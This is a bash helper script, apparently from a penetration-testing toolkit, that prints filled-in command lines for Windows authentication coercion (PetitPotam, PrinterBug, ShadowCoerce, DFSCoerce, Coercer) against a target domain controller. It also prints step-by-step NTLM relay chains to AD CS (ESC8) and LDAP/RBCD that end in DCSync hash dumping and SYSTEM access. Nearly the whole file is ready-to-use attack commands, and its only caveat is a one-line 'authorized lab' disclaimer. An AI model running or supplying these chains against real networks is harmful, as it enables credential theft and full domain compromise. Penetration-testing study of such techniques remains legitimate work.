#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Windows Authentication Coercion Engine
#
# Usage:
#   ./coercion_helper.sh <TARGET_DC> <LISTENER_IP> [DOMAIN] [USER] [PASS]
#
# Methods:
#   PetitPotam (MS-EFSR), PrinterBug (MS-RPRN), ShadowCoerce (MS-FSRVP), DFSCoerce
#
# Example:
#   ./coercion_helper.sh 10.10.10.10 192.168.45.178
#   ./coercion_helper.sh 10.10.10.10 192.168.45.178 corp.local lowuser 'Pass123'
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

TARGET_DC="${1:-}"
LISTENER_IP="${2:-}"
DOMAIN="${3:-}"
USER="${4:-}"
PASS="${5:-}"

if [[ -z "$TARGET_DC" || -z "$LISTENER_IP" ]]; then
    echo "Usage: $0 <TARGET_DC_IP> <LISTENER_IP> [DOMAIN] [USER] [PASS]"
    echo "  Example: $0 10.10.10.10 192.168.45.178"
    exit 1
fi

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║      WINDOWS AUTHENTICATION COERCION ENGINE              ║"
echo "║      PetitPotam | PrinterBug | ShadowCoerce | DFSCoerce  ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Target DC   : $TARGET_DC"
echo "Listener IP : $LISTENER_IP"
echo

# ─────────────────────────────────────────────
# 1. Coercion Methods
# ─────────────────────────────────────────────
label "1. COERCION METHOD CATALOG & LAUNCH COMMANDS"

echo -e "${GREEN}[1] PetitPotam (MS-EFSR - EfsRpcOpenFileRaw):${NC}"
echo "  # Anonymous / Unauthenticated coercion (unpatched DCs):"
echo "  python3 PetitPotam.py $LISTENER_IP $TARGET_DC"
echo "  # Authenticated coercion:"
echo "  python3 PetitPotam.py -u '$USER' -p '$PASS' -d '$DOMAIN' $LISTENER_IP $TARGET_DC"
echo

echo -e "${GREEN}[2] PrinterBug / SpoolSample (MS-RPRN):${NC}"
echo "  # Requires any valid domain user account:"
echo "  python3 dementor.py -u '$USER' -p '$PASS' -d '$DOMAIN' $LISTENER_IP $TARGET_DC"
echo "  # Or impacket printerbug:"
echo "  impacket-printerbug '${DOMAIN}/${USER}:${PASS}@${TARGET_DC}' $LISTENER_IP"
echo

echo -e "${GREEN}[3] ShadowCoerce (MS-FSRVP):${NC}"
echo "  # Coerce authentication via File Server Remote VSS Protocol:"
echo "  python3 shadowcoerce.py -u '$USER' -p '$PASS' -d '$DOMAIN' -listener $LISTENER_IP $TARGET_DC"
echo

echo -e "${GREEN}[4] DFSCoerce (MS-DFSNM):${NC}"
echo "  # Coerce authentication via Distributed File System Namespace Management:"
echo "  python3 dfscoerce.py -u '$USER' -p '$PASS' -d '$DOMAIN' -listener $LISTENER_IP $TARGET_DC"
echo

echo -e "${GREEN}[5] Coercer (All-In-One Automated Tool):${NC}"
echo "  coercer coerce -u '$USER' -p '$PASS' -d '$DOMAIN' -l $LISTENER_IP -t $TARGET_DC"
echo

# ─────────────────────────────────────────────
# 2. Complete Exploitation Relay Chains
# ─────────────────────────────────────────────
label "2. POPULAR ATTACK RELAY CHAINS"

cat << 'CHAINS'
  [Chain A] DC Machine Account Coercion -> ADCS ESC8 (Full Domain Compromise):
    1. Start Relay on Kali targeting CA Web Enrollment:
       ntlmrelayx.py -t http://CA_SERVER/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
    2. Trigger PetitPotam / PrinterBug:
       python3 PetitPotam.py KALI_IP DC_IP
    3. ntlmrelayx receives DC$ computer account connection, relays to CA, and requests Certificate (DC.pfx)
    4. Authenticate as Domain Controller with PKINIT:
       certipy auth -pfx DC.pfx -dc-ip DC_IP
    5. Perform DCSync to dump all domain NT hashes!

  [Chain B] Coercion -> SMB to LDAP Relay (RBCD / Shadow Credentials):
    1. Start Relay targeting Domain Controller LDAP:
       ntlmrelayx.py -t ldap://DC_IP --delegate-access --escalate-user lowpriv
    2. Trigger Coercion against file server:
       python3 shadowcoerce.py -u user -p pass -d domain.local -listener KALI_IP FILE_SERVER_IP
    3. ntlmrelayx configures Resource-Based Constrained Delegation (RBCD) on victim server
    4. S4U2Proxy impersonation -> full SYSTEM access on target server!
CHAINS

echo
ok "Coercion helper ready."
